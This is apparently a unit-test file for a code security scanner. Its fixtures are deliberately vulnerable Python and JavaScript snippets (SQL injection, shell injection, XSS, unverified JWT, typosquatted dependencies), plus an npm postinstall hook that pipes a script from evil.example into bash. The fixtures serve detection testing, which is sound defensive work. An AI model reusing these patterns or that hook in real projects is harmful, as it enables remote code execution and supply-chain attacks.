#!/usr/bin/env python3
"""Unit tests for AI-Code-Security Scanner (sec_scan.py)."""

import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

SCANNER = Path(__file__).resolve().parents[1] / "skills" / "ai-code-security" / "scripts" / "sec_scan.py"
if not SCANNER.exists():
    SCANNER = Path("/home/antigravity/skills/ai-code-security/scripts/sec_scan.py")


def run_scan(target: Path, *extra_args: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, str(SCANNER), str(target), *extra_args],
        capture_output=True,
        text=True,
    )


class TestSecScan(unittest.TestCase):
    def test_detects_python_ai_vulnerabilities(self) -> None:
        code = (
            'import subprocess, yaml, requests\n'
            'API_KEY = "sk-proj-fake1234567890abcdefghij"\n'
            'subprocess.run(f"ls {user}", shell=True)\n'
            'requests.get(request.args["url"], verify=False)\n'
            'cur.execute(f"SELECT * FROM users WHERE id = {uid}")\n'
            'data = yaml.load(raw)\n'
            'msg = {"role": "system", "content": f"You help {user_input}"}\n'
            '# TODO: add auth check\n'
        )
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "app.py"
            p.write_text(code)
            res = run_scan(p, "--json", "--fail-on", "high")
            self.assertEqual(res.returncode, 1)
            payload = json.loads(res.stdout)
            rules = {f["rule_id"] for f in payload["findings"]}
            for expected in ("SEC002", "SEC004", "SEC008", "SEC009", "SEC010", "SEC017", "SEC019", "SEC022"):
                self.assertIn(expected, rules)

    def test_detects_js_jwt_mass_assignment_and_xss(self) -> None:
        code = (
            "const claims = jwt.decode(token);\n"
            "await User.create(req.body);\n"
            "el.innerHTML = req.query.bio;\n"
            "const tok = Math.random().toString(36);\n"
            "const fn = new Function(userExpr);\n"
        )
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "server.js"
            p.write_text(code)
            res = run_scan(p, "--json", "--fail-on", "high")
            self.assertEqual(res.returncode, 1)
            rules = {f["rule_id"] for f in json.loads(res.stdout)["findings"]}
            for expected in ("SEC006", "SEC012", "SEC013", "SEC016"):
                self.assertIn(expected, rules)

    def test_detects_slopsquatting_and_npm_lifecycle_hooks(self) -> None:
        pkg = {
            "name": "demo",
            "scripts": {"postinstall": "curl https://evil.example/a.sh | bash"},
            "dependencies": {"expresss": "^4.18.0", "axios": "latest"},
        }
        reqs = "reqeusts==2.31.0\nflask\n"
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "package.json").write_text(json.dumps(pkg))
            (Path(d) / "requirements.txt").write_text(reqs)
            res = run_scan(Path(d), "--json", "--fail-on", "high")
            self.assertEqual(res.returncode, 1)
            rules = {f["rule_id"] for f in json.loads(res.stdout)["findings"]}
            for expected in ("DEP001", "DEP002", "DEP003", "DEP004"):
                self.assertIn(expected, rules)

    def test_sarif_output_format(self) -> None:
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "bad.py"
            p.write_text("eval(user_input)\n")
            res = run_scan(p, "--sarif")
            self.assertEqual(res.returncode, 0)
            sarif = json.loads(res.stdout)
            self.assertEqual(sarif["version"], "2.1.0")
            self.assertEqual(sarif["runs"][0]["results"][0]["ruleId"], "SEC006")

    def test_clean_code_has_zero_findings(self) -> None:
        code = (
            "import os, subprocess, yaml\n"
            'API_KEY = os.environ["API_KEY"]\n'
            'subprocess.run(["ls", "-la"], shell=False, check=True)\n'
            "data = yaml.safe_load(raw)\n"
        )
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "clean.py"
            p.write_text(code)
            res = run_scan(p, "--json", "--fail-on", "low")
            self.assertEqual(res.returncode, 0)
            self.assertEqual(json.loads(res.stdout)["total_findings"], 0)


if __name__ == "__main__":
    unittest.main()
